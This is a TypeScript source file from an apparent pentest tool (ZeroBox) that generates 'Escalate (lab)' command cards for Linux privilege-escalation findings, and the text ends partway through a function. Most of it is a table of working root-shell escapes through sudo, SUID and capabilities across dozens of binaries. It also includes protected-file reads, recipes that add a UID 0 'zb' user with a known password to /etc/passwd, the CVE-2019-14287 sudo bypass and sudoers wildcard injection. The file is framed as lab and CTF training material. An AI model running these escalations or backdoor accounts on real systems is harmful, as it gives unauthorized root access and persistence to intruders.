/**
 * "Escalate (lab)" next steps for PrivEsc findings.
 *
 * Original ZeroBox guidance, written for authorized CTF / OSCP-style lab machines.
 * Built from archetype x context templates plus a small set of per-binary overrides.
 * The exact full path and the exact sudo rule arguments from the finding are always used.
 */

import { quotePosixPath } from '../utils/privescDetect';
import type {
  BinaryArchetype,
  BinaryAuditProfile,
  BinaryCommandAudit,
  BinaryContext,
} from './privescBinaries';

export type EscalationCard = BinaryCommandAudit & { kind: 'escalate' };

export interface EscalationOptions {
  /** Arguments fixed by the sudo rule, e.g. `/var/log/app/*.log`. */
  sudoArgs?: string;
  /** True when the sudo rule carries NOPASSWD. Undefined = unknown (reference view). */
  hasNoPasswd?: boolean;
  /** Run-as user from the sudo rule, e.g. `root` or `(root)` or `user2`. */
  runAs?: string;
  /** Capability string from getcap, e.g. `cap_setuid+ep`. */
  capability?: string;
  /** File to read or write in file-read / file-write steps. */
  targetFile?: string;
}

export type SpecialEscalationKind =
  | 'docker-group'
  | 'lxd-group'
  | 'disk-group'
  | 'writable-passwd'
  | 'writable-shadow'
  | 'writable-sudoers'
  | 'writable-cron'
  | 'ld-preload'
  | 'ld-library-path'
  | 'sudo-all'
  | 'nfs-no-root-squash';

const ANCHOR: Record<BinaryContext, string> = {
  sudo: 'sudo',
  suid: 'suid',
  cap: 'capabilities',
  'file-read': 'file-read',
  'file-write': 'file-write',
  shell: 'shell',
  'lib-load': 'library-load',
};

/** External reference link for a binary, anchored at the relevant context. Never fetched. */
export function binaryReferenceUrl(name: string, context?: BinaryContext): string {
  const base = `https://gtfobins.github.io/gtfobins/${encodeURIComponent(name)}/`;
  return context ? `${base}#${ANCHOR[context]}` : base;
}

/** Recipe: given the invocation prefix (e.g. `sudo /usr/bin/find` or `/usr/bin/find`), return the command. */
type Recipe = {
  cmd: (p: string, t: string) => string;
  how: string;
};

type ContextRecipes = Partial<Record<'sudo' | 'suid' | 'cap' | 'file-read' | 'file-write', Recipe>>;

// --- Per-family recipes -------------------------------------------------------

const PY: ContextRecipes = {
  sudo: { cmd: (p) => `${p} -c 'import os; os.system("/bin/sh")'`, how: 'Python runs a shell as the sudo target user.' },
  suid: { cmd: (p) => `${p} -c 'import os; os.execl("/bin/sh", "sh", "-p")'`, how: 'execl keeps the effective UID; `-p` stops sh from dropping it.' },
  cap: { cmd: (p) => `${p} -c 'import os; os.setuid(0); os.system("/bin/sh")'`, how: 'cap_setuid lets Python switch its real UID to 0 before starting a shell.' },
  'file-read': { cmd: (p, t) => `${p} -c 'print(open("${t}").read())'`, how: 'Reads the file with the elevated privileges.' },
};

const RECIPES: Record<string, ContextRecipes> = {
  python: PY,
  python2: PY,
  python3: PY,
  perl: {
    sudo: { cmd: (p) => `${p} -e 'exec "/bin/sh";'`, how: 'Perl replaces itself with a shell.' },
    suid: { cmd: (p) => `${p} -e 'delete @ENV{qw(IFS CDPATH ENV BASH_ENV)}; $ENV{PATH}="/bin:/usr/bin"; exec "/bin/sh", "-p";'`, how: 'SUID perl runs in taint mode, so the environment is cleaned before exec; `-p` keeps the elevated effective UID.' },
    cap: { cmd: (p) => `${p} -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'`, how: 'cap_setuid lets Perl call setuid(0) before starting the shell.' },
    'file-read': { cmd: (p, t) => `${p} -ne print ${t}`, how: 'Prints every line of the file with the elevated privileges.' },
  },
  ruby: {
    sudo: { cmd: (p) => `${p} -e 'exec "/bin/sh"'`, how: 'Ruby replaces itself with a shell.' },
    cap: { cmd: (p) => `${p} -e 'Process::Sys.setuid(0); exec "/bin/sh"'`, how: 'cap_setuid lets Ruby switch to UID 0 first.' },
    'file-read': { cmd: (p, t) => `${p} -e 'puts File.read("${t}")'`, how: 'Reads the file with the elevated privileges.' },
  },
  php: {
    sudo: { cmd: (p) => `${p} -r 'system("/bin/sh");'`, how: 'PHP runs a shell as the sudo target user.' },
    suid: { cmd: (p) => `${p} -r 'pcntl_exec("/bin/sh", ["-p"]);'`, how: 'Needs the pcntl extension; `-p` keeps the elevated UID.' },
    cap: { cmd: (p) => `${p} -r 'posix_setuid(0); system("/bin/sh");'`, how: 'cap_setuid lets PHP switch to UID 0 first (posix extension).' },
    'file-read': { cmd: (p, t) => `${p} -r 'readfile("${t}");'`, how: 'Reads the file with the elevated privileges.' },
  },
  node: {
    sudo: { cmd: (p) => `${p} -e 'require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})'`, how: 'Node spawns an interactive shell.' },
    suid: { cmd: (p) => `${p} -e 'require("child_process").spawn("/bin/sh", ["-p"], {stdio: [0, 1, 2]})'`, how: '`-p` keeps the elevated effective UID.' },
    cap: { cmd: (p) => `${p} -e 'process.setuid(0); require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})'`, how: 'cap_setuid lets Node switch to UID 0 first.' },
    'file-read': { cmd: (p, t) => `${p} -e 'process.stdout.write(require("fs").readFileSync("${t}"))'`, how: 'Reads the file with the elevated privileges.' },
  },
  lua: {
    sudo: { cmd: (p) => `${p} -e 'os.execute("/bin/sh")'`, how: 'Lua runs a shell.' },
    'file-read': { cmd: (p, t) => `${p} -e 'local f=io.open("${t}"); print(f:read("*a"))'`, how: 'Reads the file with the elevated privileges.' },
  },
  awk: {
    sudo: { cmd: (p) => `${p} 'BEGIN {system("/bin/sh")}'`, how: 'awk runs a shell from its BEGIN block.' },
    suid: { cmd: (p, t) => `${p} '//' ${t}`, how: 'system() goes through sh, which drops SUID, so use awk to read files instead.' },
    'file-read': { cmd: (p, t) => `${p} '//' ${t}`, how: 'Prints every line of the file.' },
  },
  find: {
    sudo: { cmd: (p) => `${p} . -exec /bin/sh \\; -quit`, how: 'find runs the shell as its -exec action.' },
    suid: { cmd: (p) => `${p} . -exec /bin/sh -p \\; -quit`, how: '`-p` keeps the elevated effective UID.' },
  },
  env: {
    sudo: { cmd: (p) => `${p} /bin/sh`, how: 'env just runs the program it is given.' },
    suid: { cmd: (p) => `${p} /bin/sh -p`, how: '`-p` keeps the elevated effective UID.' },
  },
  vim: {
    sudo: { cmd: (p) => `${p} -c ':!/bin/sh'`, how: 'vim runs a shell command from its command line. If `:!` is blocked, try `-c \':py3 import os; os.execl("/bin/sh", "sh")\'` (needs +python3 in `vim --version`).' },
    suid: { cmd: (p) => `${p} -c ':py3 import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")'`, how: 'Needs +python3 in `vim --version`; `-p` keeps the elevated UID.' },
    cap: { cmd: (p) => `${p} -c ':py3 import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'`, how: 'Needs +python3; cap_setuid lets vim\'s Python switch to UID 0.' },
    'file-read': { cmd: (p, t) => `${p} ${t}`, how: 'Opens the protected file in vim.' },
  },
  // rvim/rview: restricted mode also blocks the Python/Lua interfaces on Vim 8.2+, so they get the reference card.
  nvim: {
    sudo: { cmd: (p) => `${p} -c ':lua os.execute("reset; exec sh")'`, how: 'Neovim runs `:!` without a terminal, so use its Lua to start the shell.' },
    suid: { cmd: (p) => `${p} -c ':py3 import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")'`, how: 'Needs the pynvim Python provider (check `:checkhealth provider`); `-p` keeps the elevated UID.' },
    cap: { cmd: (p) => `${p} -c ':py3 import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'`, how: 'Needs the pynvim Python provider (check `:checkhealth provider`); cap_setuid lets it switch to UID 0.' },
    'file-read': { cmd: (p, t) => `${p} ${t}`, how: 'Opens the protected file in Neovim.' },
  },
  less: {
    sudo: { cmd: (p) => `${p} /etc/profile`, how: 'Inside less, type `!/bin/sh` and press Enter.' },
    suid: { cmd: (p, t) => `${p} ${t}`, how: 'SUID less reads protected files. Its `!` shell escape drops privileges.' },
  },
  more: {
    sudo: { cmd: (p) => `TERM= ${p} /etc/profile`, how: 'Make the terminal small so more pauses, then type `!/bin/sh`.' },
    suid: { cmd: (p, t) => `${p} ${t}`, how: 'SUID more reads protected files.' },
  },
  man: {
    sudo: { cmd: (p) => `${p} man`, how: 'man opens a pager: type `!/bin/sh` and press Enter. Minimized Ubuntu images have no man pages (`unminimize` adds them).' },
  },
  git: {
    sudo: { cmd: (p) => `${p} -p help config`, how: 'git opens its pager: type `!/bin/sh` and press Enter.' },
  },
  journalctl: {
    sudo: { cmd: (p) => p, how: 'Make the terminal small so the pager opens, then type `!/bin/sh`. systemd 247+ (Ubuntu 22.04+, Debian 11+) runs the pager in secure mode under sudo, which blocks `!`; check `systemctl --version`.' },
  },
  systemctl: {
    sudo: { cmd: (p) => `${p} status`, how: 'Make the terminal small so the pager opens, then type `!/bin/sh`. systemd 247+ (Ubuntu 22.04+, Debian 11+) blocks `!` in the pager under sudo; there, look for a writable unit file instead.' },
  },
  tar: {
    sudo: { cmd: (p) => `${p} -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh`, how: 'tar runs the checkpoint action as a command.' },
    'file-read': { cmd: (p, t) => `${p} -cf /tmp/zb.tar ${t} && tar -xOf /tmp/zb.tar`, how: 'Archives the protected file, then prints it.' },
  },
  zip: {
    sudo: { cmd: (p) => `TF=$(mktemp -u); ${p} $TF /etc/hosts -T -TT 'sh #'`, how: 'zip runs the -TT test command through a shell.' },
  },
  rsync: {
    sudo: { cmd: (p) => `${p} -e 'sh -c "sh 0<&2 1>&2"' 127.0.0.1:/dev/null`, how: 'rsync runs its remote shell option locally.' },
  },
  nmap: {
    sudo: { cmd: (p) => `TF=$(mktemp); echo 'os.execute("/bin/sh")' > $TF; ${p} --script=$TF`, how: 'Runs a Lua script as root (`--script` exists on nmap 4.x and later). What you type is not echoed: run `reset` first. Very old nmap (2.02-5.21) also has `--interactive`, then `!sh`.' },
  },
  gdb: {
    sudo: { cmd: (p) => `${p} -nx -ex '!sh' -ex quit`, how: 'gdb runs a shell command.' },
    suid: { cmd: (p) => `${p} -nx -ex 'python import os; os.execl("/bin/sh", "sh", "-p")' -ex quit`, how: 'Needs Python support in gdb; `-p` keeps the elevated UID.' },
    cap: { cmd: (p) => `${p} -nx -ex 'python import os; os.setuid(0)' -ex '!sh' -ex quit`, how: 'Needs Python support in gdb; cap_setuid lets its Python switch to UID 0 first.' },
  },
  docker: {
    sudo: { cmd: (p) => `${p} run -v /:/mnt --rm -it alpine chroot /mnt sh`, how: 'Mounts the host root filesystem in a container. Use any image from `docker images` instead of alpine.' },
  },
  mysql: {
    sudo: { cmd: (p) => `${p} -e '\\! /bin/sh'`, how: 'The mysql client runs a shell command, but `-e` connects first: it needs a running server you can log in to (add `-u` / `-p` if needed).' },
  },
  sqlite3: {
    sudo: { cmd: (p) => `${p} /dev/null '.shell /bin/sh'`, how: 'sqlite3 runs a shell command.' },
  },
  apt: {
    sudo: { cmd: (p) => `${p} update -o APT::Update::Pre-Invoke::=/bin/sh`, how: 'apt runs the Pre-Invoke hook as root before updating, so you get a shell without needing internet.' },
  },
  'apt-get': {
    sudo: { cmd: (p) => `${p} update -o APT::Update::Pre-Invoke::=/bin/sh`, how: 'apt runs the Pre-Invoke hook as root before updating, so you get a shell without needing internet.' },
  },
  pip: {
    sudo: {
      cmd: (p) => `TF=$(mktemp -d); echo "import os; os.execl('/bin/sh', 'sh', '-c', 'sh <$(tty) >$(tty) 2>$(tty)')" > $TF/setup.py; ${p} install $TF`,
      how: 'pip runs setup.py as root during install. On pip 23+ with an externally managed Python (Debian 12, Ubuntu 23.04+), add `--break-system-packages --no-build-isolation`.',
    },
  },
  gcc: {
    sudo: { cmd: (p) => `${p} -wrapper /bin/sh,-s .`, how: 'gcc runs the wrapper program instead of its compiler stages.' },
  },
  make: {
    sudo: { cmd: (p) => `${p} -s --eval=$'x:\\n\\t-/bin/sh'`, how: 'make runs the injected recipe as a shell command.' },
  },
  strace: {
    sudo: { cmd: (p) => `${p} -o /dev/null /bin/sh`, how: 'strace starts the shell it traces.' },
    suid: { cmd: (p) => `${p} -o /dev/null /bin/sh -p`, how: '`-p` keeps the elevated effective UID.' },
  },
  nano: {
    sudo: { cmd: (p) => p, how: 'Inside nano press Ctrl+R then Ctrl+X, type `reset; sh 1>&0 2>&0` and press Enter.' },
  },
  ed: {
    sudo: { cmd: (p) => p, how: 'Inside ed, type `!/bin/sh` and press Enter.' },
  },
  emacs: {
    sudo: { cmd: (p) => `${p} -Q -nw --eval '(term "/bin/sh")'`, how: 'emacs opens a terminal running a shell.' },
  },
  cp: {
    sudo: { cmd: (p) => passwdAppendVia(`${p} /tmp/zb.passwd /etc/passwd`), how: 'Replaces /etc/passwd with a copy that has an extra UID 0 user `zb` (password `zerobox`).' },
    suid: { cmd: (p) => passwdAppendVia(`${p} /tmp/zb.passwd /etc/passwd`), how: 'Replaces /etc/passwd with a copy that has an extra UID 0 user `zb` (password `zerobox`).' },
  },
  tee: {
    sudo: { cmd: (p) => `echo "zb:$(openssl passwd -1 -salt zb zerobox):0:0:root:/root:/bin/bash" | ${p} -a /etc/passwd && su zb`, how: 'Appends a UID 0 user (password `zerobox`) to /etc/passwd.' },
    suid: { cmd: (p) => `echo "zb:$(openssl passwd -1 -salt zb zerobox):0:0:root:/root:/bin/bash" | ${p} -a /etc/passwd && su zb`, how: 'Appends a UID 0 user (password `zerobox`) to /etc/passwd.' },
  },
  base64: {
    'file-read': { cmd: (p, t) => `${p} ${t} | base64 -d`, how: 'Encodes the protected file with privileges, decodes it as you.' },
  },
  xxd: {
    'file-read': { cmd: (p, t) => `${p} ${t} | xxd -r`, how: 'Dumps the protected file with privileges, reverses it as you.' },
  },
  // Readers whose plain `<reader> FILE` form does not print the file as-is.
  // The file comes right after the program so the same form also works for `*` rules.
  ag: reader((p, t) => `${p} . ${t}`, 'ag takes the pattern first; `.` matches every non-empty line.'),
  rg: reader((p, t) => `${p} '' ${t}`, 'rg takes the pattern first; the empty pattern matches every line.'),
  head: reader((p, t) => `${p} ${t} -n 1000000`, 'Prints the whole file instead of the first 10 lines.'),
  tail: reader((p, t) => `${p} ${t} -n +1`, 'Prints the whole file instead of the last 10 lines.'),
  od: reader((p, t) => `${p} ${t} -An -c`, 'Prints the file one character at a time.'),
  hexdump: reader((p, t) => `${p} ${t} -C`, 'Prints a hex dump with the text alongside.'),
  base32: reader((p, t) => `${p} ${t} | base32 -d`, 'Encodes the file with privileges, decodes it as you.'),
  basenc: reader((p, t) => `${p} ${t} --base64 | base64 -d`, 'basenc needs an encoding; this encodes with privileges and decodes as you.'),
  tac: reader((p, t) => `${p} ${t} | tac`, 'tac prints the lines in reverse; the second tac (as you) restores the order.'),
  rev: reader((p, t) => `${p} ${t} | rev`, 'rev reverses each line; the second rev (as you) restores it.'),
  shuf: reader((p, t) => `${p} ${t}`, 'Prints every line, in shuffled order.'),
  // Wrappers whose arguments differ from `<wrapper> /bin/sh`.
  choom: {
    sudo: { cmd: (p) => `${p} -n 0 /bin/sh`, how: 'choom needs an OOM score before the program.' },
    suid: { cmd: (p) => `${p} -n 0 -- /bin/sh -p`, how: '`-p` keeps the elevated effective UID.' },
  },
  setlock: {
    sudo: { cmd: (p) => `${p} /tmp/zb.lock /bin/sh`, how: 'setlock takes a lock file before the program.' },
    suid: { cmd: (p) => `${p} /tmp/zb.lock /bin/sh -p`, how: '`-p` keeps the elevated effective UID.' },
  },
  sg: { sudo: { cmd: (p) => `${p} root`, how: 'sg with only a group name starts a shell with that group, as the sudo target user.' } },
  busybox: {
    sudo: { cmd: (p) => `${p} sh`, how: 'busybox needs the applet name; `sh` starts its shell.' },
    suid: { cmd: (p) => `${p} sh`, how: 'Some busybox builds drop SUID privileges: check `id` for euid=0.' },
  },
  csh: { suid: { cmd: (p) => `${p} -b`, how: 'csh keeps the elevated UID; `-b` ends option parsing.' } },
  tcsh: { suid: { cmd: (p) => `${p} -b`, how: 'tcsh keeps the elevated UID; `-b` ends option parsing.' } },
  fish: { suid: { cmd: (p) => p, how: 'fish has no `-p`; check `id` for euid=0.' } },
  sash: { suid: { cmd: (p) => p, how: 'sash has no `-p`; check `id` for euid=0.' } },
  yash: { suid: { cmd: (p) => p, how: 'yash has no `-p`; check `id` for euid=0.' } },
  rc: { suid: { cmd: (p) => p, how: 'rc has no `-p`; check `id` for euid=0.' } },
  script: { sudo: { cmd: (p) => `${p} -q /dev/null`, how: 'script starts a shell and logs to /dev/null.' } },
  timeout: {
    sudo: { cmd: (p) => `${p} --foreground 7d /bin/sh`, how: 'timeout needs a duration before the program, and `--foreground` keeps the shell attached to your terminal.' },
    suid: { cmd: (p) => `${p} --foreground 7d /bin/sh -p`, how: '`-p` keeps the elevated effective UID.' },
  },
  stdbuf: {
    sudo: { cmd: (p) => `${p} -i0 /bin/sh`, how: 'stdbuf needs a buffering option before the program.' },
    suid: { cmd: (p) => `${p} -i0 /bin/sh -p`, how: '`-p` keeps the elevated effective UID.' },
  },
  taskset: {
    sudo: { cmd: (p) => `${p} 1 /bin/sh`, how: 'taskset needs a CPU mask before the program.' },
    suid: { cmd: (p) => `${p} 1 /bin/sh -p`, how: '`-p` keeps the elevated effective UID.' },
  },
  setarch: {
    sudo: { cmd: (p) => `${p} $(arch) /bin/sh`, how: 'setarch needs the architecture before the program.' },
    suid: { cmd: (p) => `${p} $(arch) /bin/sh -p`, how: '`-p` keeps the elevated effective UID.' },
  },
  chroot: {
    sudo: { cmd: (p) => `${p} / /bin/sh`, how: 'chroot into / changes nothing but runs the shell.' },
    suid: { cmd: (p) => `${p} / /bin/sh -p`, how: '`-p` keeps the elevated effective UID.' },
  },
  flock: {
    sudo: { cmd: (p) => `${p} -u / /bin/sh`, how: 'flock needs a lock file before the program.' },
    suid: { cmd: (p) => `${p} -u / /bin/sh -p`, how: '`-p` keeps the elevated effective UID.' },
  },
  watch: {
    sudo: { cmd: (p) => `${p} -x sh -c 'reset; exec sh 1>&0 2>&0'`, how: 'watch runs the command and hands the terminal back to it.' },
    suid: { cmd: (p) => `${p} -x sh -p -c 'reset; exec sh -p 1>&0 2>&0'`, how: '`-p` keeps the elevated effective UID.' },
  },
  xargs: {
    sudo: { cmd: (p) => `${p} -a /dev/null sh`, how: 'xargs runs sh once with no input.' },
    suid: { cmd: (p) => `${p} -a /dev/null sh -p`, how: '`-p` keeps the elevated effective UID.' },
  },
  nohup: {
    sudo: { cmd: (p) => `${p} /bin/sh -c "sh <$(tty) >$(tty) 2>$(tty)"`, how: 'nohup redirects output, so the shell is wired back to your terminal.' },
    suid: { cmd: (p) => `${p} /bin/sh -p -c "sh -p <$(tty) >$(tty) 2>$(tty)"`, how: '`-p` keeps the elevated effective UID.' },
  },
  capsh: {
    sudo: { cmd: (p) => `${p} --`, how: 'capsh starts a shell after `--`.' },
    suid: { cmd: (p) => `${p} --gid=0 --uid=0 --`, how: 'SUID capsh can set UID and GID 0 before the shell.' },
  },
  'start-stop-daemon': {
    sudo: { cmd: (p) => `${p} -n x -S -x /bin/sh`, how: 'Starts /bin/sh as the "daemon" in the foreground.' },
    suid: { cmd: (p) => `${p} -n x -S -x /bin/sh -- -p`, how: 'Arguments after `--` go to the shell; `-p` keeps the elevated UID.' },
  },
  'run-parts': {
    sudo: { cmd: (p) => `${p} --new-session --regex '^sh$' /bin`, how: 'run-parts runs every program in /bin matching the pattern: only sh.' },
    suid: { cmd: (p) => `${p} --new-session --regex '^sh$' /bin --arg='-p'`, how: '`-p` keeps the elevated effective UID.' },
  },
  logsave: {
    sudo: { cmd: (p) => `${p} /dev/null /bin/sh -i`, how: 'logsave writes its log to /dev/null and runs the shell.' },
    suid: { cmd: (p) => `${p} /dev/null /bin/sh -i -p`, how: '`-p` keeps the elevated effective UID.' },
  },
  at: { sudo: { cmd: (p) => `echo "/bin/sh <$(tty) >$(tty) 2>$(tty)" | ${p} now; tail -f /dev/null`, how: 'The at job runs as root and is wired to your terminal. Needs the atd service running.' } },
  su: { sudo: { cmd: (p) => p, how: 'su with no user name switches to root without asking for root\'s password when run through sudo.' } },
  dmesg: { sudo: { cmd: (p) => `${p} -H`, how: 'Opens the log in a pager: type `!/bin/sh` and press Enter.' } },
  grep: { 'file-read': { cmd: (p, t) => `${p} '' ${t}`, how: 'The empty pattern matches every line.' } },
  sed: { 'file-read': { cmd: (p, t) => `${p} '' ${t}`, how: 'An empty sed script prints the file unchanged.' } },
  jq: { 'file-read': { cmd: (p, t) => `${p} -Rr . ${t}`, how: '`-R` reads raw lines instead of JSON.' } },
  diff: { 'file-read': { cmd: (p, t) => `${p} --line-format=%L /dev/null ${t}`, how: 'Prints every line that differs from an empty file: all of them.' } },
  date: { 'file-read': { cmd: (p, t) => `${p} -f ${t}`, how: 'Each line shows up in an "invalid date" error.' } },
  dd: {
    'file-read': { cmd: (p, t) => `${p} if=${t}`, how: 'Copies the protected file to stdout.' },
  },
};

// Aliases that share a family recipe.
const ALIASES: Record<string, string> = {
  gawk: 'awk', mawk: 'awk', nawk: 'awk',
  vi: 'vim', vimdiff: 'vim', view: 'vim', rview: 'rvim',
  sqlite: 'sqlite3', mariadb: 'mysql', pip3: 'pip', egrep: 'grep', fgrep: 'grep',
  nodejs: 'node', 'g++': 'gcc', cc: 'gcc',
};

function reader(form: (p: string, t: string) => string, how: string): ContextRecipes {
  const r = { cmd: form, how };
  return { sudo: r, suid: r, 'file-read': r };
}

function passwdAppendVia(copyCmd: string): string {
  return `cat /etc/passwd > /tmp/zb.passwd; echo "zb:$(openssl passwd -1 -salt zb zerobox):0:0:root:/root:/bin/bash" >> /tmp/zb.passwd; ${copyCmd} && su zb`;
}

// --- Archetype fallbacks ------------------------------------------------------

const SHELL_ARCHETYPE: ContextRecipes = {
  sudo: { cmd: (p) => p, how: 'The shell starts as the sudo target user.' },
  suid: { cmd: (p) => `${p} -p`, how: '`-p` stops the shell from dropping the elevated effective UID.' },
};

const EXEC_WRAPPER_ARCHETYPE: ContextRecipes = {
  sudo: { cmd: (p) => `${p} /bin/sh`, how: 'The wrapper runs the program it is given. Some need extra arguments first (check `--help`).' },
  suid: { cmd: (p) => `${p} /bin/sh -p`, how: '`-p` keeps the elevated effective UID.' },
};

const PAGER_ARCHETYPE: ContextRecipes = {
  sudo: { cmd: (p) => `${p} /etc/profile`, how: 'Inside the pager, type `!/bin/sh` and press Enter.' },
  suid: { cmd: (p, t) => `${p} ${t}`, how: 'Read protected files. Pager shell escapes usually drop SUID privileges.' },
};

const FILE_READER_ARCHETYPE: ContextRecipes = {
  sudo: { cmd: (p, t) => `${p} ${t}`, how: 'Reads the protected file as the sudo target user.' },
  suid: { cmd: (p, t) => `${p} ${t}`, how: 'Reads the protected file with the SUID owner\'s privileges.' },
  cap: { cmd: (p, t) => `${p} ${t}`, how: 'cap_dac_read_search / cap_dac_override bypass file read checks.' },
  'file-read': { cmd: (p, t) => `${p} ${t}`, how: 'Reads the protected file with elevated privileges.' },
};

// The generic `<wrapper> /bin/sh`, `<reader> FILE` and pager forms only work for these.
// Everything else gets its own recipe above or the reference card.
const GENERIC_OK: Partial<Record<BinaryArchetype, ReadonlySet<string>>> = {
  'exec-wrapper': new Set(['nice', 'ionice', 'time', 'unshare', 'nsenter', 'rlwrap', 'ssh-agent', 'sudo', 'pkexec', 'multitime', 'pexec', 'softlimit', 'torify', 'torsocks', 'fakeroot']),
  'file-reader': new Set(['cat', 'nl', 'sort', 'uniq', 'strings', 'fold', 'hd', 'fmt', 'pr', 'expand', 'unexpand', 'paste', 'column', 'iconv']),
  pager: new Set(['less', 'more', 'pg', 'man']),
};

function genericAllowed(arch: BinaryArchetype, name: string): boolean {
  const ok = GENERIC_OK[arch];
  return !ok || ok.has(name);
}

const ARCHETYPE_RECIPES: Partial<Record<BinaryArchetype, ContextRecipes>> = {
  shell: SHELL_ARCHETYPE,
  'exec-wrapper': EXEC_WRAPPER_ARCHETYPE,
  pager: PAGER_ARCHETYPE,
  'file-reader': FILE_READER_ARCHETYPE,
};

// --- Builders -----------------------------------------------------------------

/** True when the run-as list is `ALL` minus root, e.g. `(ALL, !root)`. */
export function isAllExceptRoot(runAs: string | undefined): boolean {
  return /!\s*root\b/i.test(runAs ?? '');
}

function sudoPrefix(runAs: string | undefined): string {
  // `(ALL, !root)`: sudo before 1.8.28 treats user id -1 as root (CVE-2019-14287).
  if (isAllExceptRoot(runAs)) return 'sudo -u#-1';
  const user = (runAs ?? '').replace(/[()]/g, '').split(/[:,]/)[0].trim();
  if (!user || user.toLowerCase() === 'root' || user.toUpperCase() === 'ALL') return 'sudo';
  return `sudo -u ${user}`;
}

function fillWildcards(args: string): string {
  return args.replace(/\*/g, 'x');
}

/** The allowed command line for a sudo rule: full path plus its fixed arguments with wildcards filled. */
export function allowedSudoCommandLine(fullPath: string, sudoArgs?: string): string {
  const { quoted } = quotePosixPath(fullPath);
  const args = sudoArgs?.trim();
  return args ? `${quoted} ${fillWildcards(args)}` : quoted;
}

const PREFIX_MARK = '\u0000P\u0000';

/** Flags a recipe adds after the program path, or null when the recipe needs setup before the program. */
function recipeFlags(recipe: Recipe, target: string): string | null {
  const cmd = recipe.cmd(PREFIX_MARK, target);
  if (!cmd.startsWith(PREFIX_MARK)) return null;
  const flags = cmd.slice(PREFIX_MARK.length).trim();
  return flags || null;
}

function card(context: BinaryContext, label: string, command: string, howItWorks: string, fullPathWhy: string, needsPathWarning: boolean): EscalationCard {
  return { kind: 'escalate', context, label, command, howItWorks, fullPathWhy, needsPathWarning };
}

function findRecipe(profile: BinaryAuditProfile | null, name: string, ctx: keyof ContextRecipes): Recipe | undefined {
  const family = ALIASES[name] ?? name;
  const own = RECIPES[family]?.[ctx];
  if (own) return own;
  const arch = profile?.archetype;
  if (!arch || !genericAllowed(arch, family)) return undefined;
  return ARCHETYPE_RECIPES[arch]?.[ctx];
}

const IN_PROGRAM_ESCAPE: Record<string, string> = {
  vim: 'Inside vim type `:set shell=/bin/sh` then `:shell`.',
  nvim: 'Inside nvim type `:lua os.execute("reset; exec sh")`.',
  less: 'Inside less type `!/bin/sh`.',
  more: 'Inside more type `!/bin/sh` (shrink the terminal so it pauses).',
  man: 'Inside the pager type `!/bin/sh`.',
  nano: 'Inside nano press Ctrl+R then Ctrl+X, type `reset; sh 1>&0 2>&0`.',
  ed: 'Inside ed type `!/bin/sh`.',
  emacs: 'Inside emacs press Alt+X, type `term`, press Enter twice.',
};

const INTERPRETERS = new Set(['python', 'python2', 'python3', 'perl', 'ruby', 'php', 'node', 'lua', 'bash', 'sh', 'dash', 'zsh']);
const FIND_ARG_PREDICATES = new Set(['-name', '-iname', '-path', '-ipath', '-wholename', '-iwholename', '-regex', '-iregex', '-lname', '-ilname']);

/**
 * find needs every path before its expression, so the generic "repeat the fixed part" trick breaks it.
 * Put an always-reached `-exec` inside the part the first `*` covers instead.
 */
function findWildcardArgs(before: string, after: string): string {
  const exec = '-exec /bin/sh \\; -quit';
  const tokens = before.trimEnd().split(/\s+/);
  const last = tokens[tokens.length - 1] ?? '';
  if (/\s$/.test(before) && FIND_ARG_PREDICATES.has(last)) {
    // `-name x -o -exec sh ; -quit -o -name y<rest>`: the first test fails, so -exec runs on the first file.
    return `${fillWildcards(before)}x -o ${exec}${after ? ` -o ${last} y${fillWildcards(after)}` : ''}`;
  }
  // `*` in the path: the path ends where the `*` starts, then the expression follows.
  return `${fillWildcards(before)} ${exec}${after ? ` -o -name y${fillWildcards(after)}` : ''}`;
}

const WILDCARD_VIA_SH = new Set(['nice', 'ionice', 'time', 'unshare', 'nsenter', 'rlwrap', 'ssh-agent', 'sudo', 'pkexec', 'env', 'fakeroot', 'multitime', 'pexec', 'softlimit', 'torify', 'torsocks', 'strace']);
const SCRIPT_PAYLOAD: Record<string, [string, string]> = {
  python: ['py', 'import os; os.execl("/bin/sh", "sh")'],
  python2: ['py', 'import os; os.execl("/bin/sh", "sh")'],
  python3: ['py', 'import os; os.execl("/bin/sh", "sh")'],
  perl: ['pl', 'exec "/bin/sh";'],
  ruby: ['rb', 'exec "/bin/sh"'],
  php: ['php', '<?php system("/bin/sh");'],
  node: ['js', 'require("child_process").spawnSync("/bin/sh", {stdio: "inherit"})'],
  lua: ['lua', 'os.execute("/bin/sh")'],
  bash: ['sh', 'exec /bin/sh'], sh: ['sh', 'exec /bin/sh'], dash: ['sh', 'exec /bin/sh'], zsh: ['sh', 'exec /bin/sh'],
};
const MULTI_FILE_READERS = new Set(['head', 'tail', 'od', 'hexdump']);
const TRAVERSAL_HOW = 'A `*` in a sudoers rule also matches `/` and `..`, so the path can climb out of the folder to a file or program you choose (the folder before the `*` must exist).';

/**
 * Extra cards for a sudo rule whose arguments contain `*`. Only built where the result is known to run:
 * vim-style flags after a file, find's expression, or a `../` path out of the folder.
 */
function wildcardSudoCards(name: string, family: string, profile: BinaryAuditProfile | null, quoted: string, prefix: string, args: string, needsWarning: boolean, target: string): EscalationCard[] {
  const star = args.indexOf('*');
  const before = args.slice(0, star);
  const after = args.slice(star + 1);
  const why = `The full argument string must still match \`${args}\`.`;
  const mk = (label: string, argStr: string, how: string, setup = '') =>
    card('sudo', label, `${setup}${prefix} ${quoted} ${argStr}`, how, why, needsWarning);
  const recipe = findRecipe(profile, name, 'sudo');

  if (family === 'find' && recipe) {
    return [mk('Wildcard: slip -exec into the *', findWildcardArgs(before, after),
      'A `*` in a sudoers rule also matches spaces, so `-exec` can sit inside the part the `*` covers while the rest of the pattern still matches. find needs its paths first, so the shell action goes into the expression. If the path before it does not exist, change it to one that does and still matches.')];
  }
  if ((family === 'vim' || family === 'nvim') && recipe) {
    // vim takes several files and reads `-c` anywhere, so the flags can go after a file name.
    const flags = recipeFlags(recipe, target);
    if (!flags) return [];
    const injected = after.trim() === ''
      ? `${fillWildcards(before)}x ${flags}`
      : `${fillWildcards(before)}x ${flags} ${fillWildcards(before)}y${fillWildcards(after)}`;
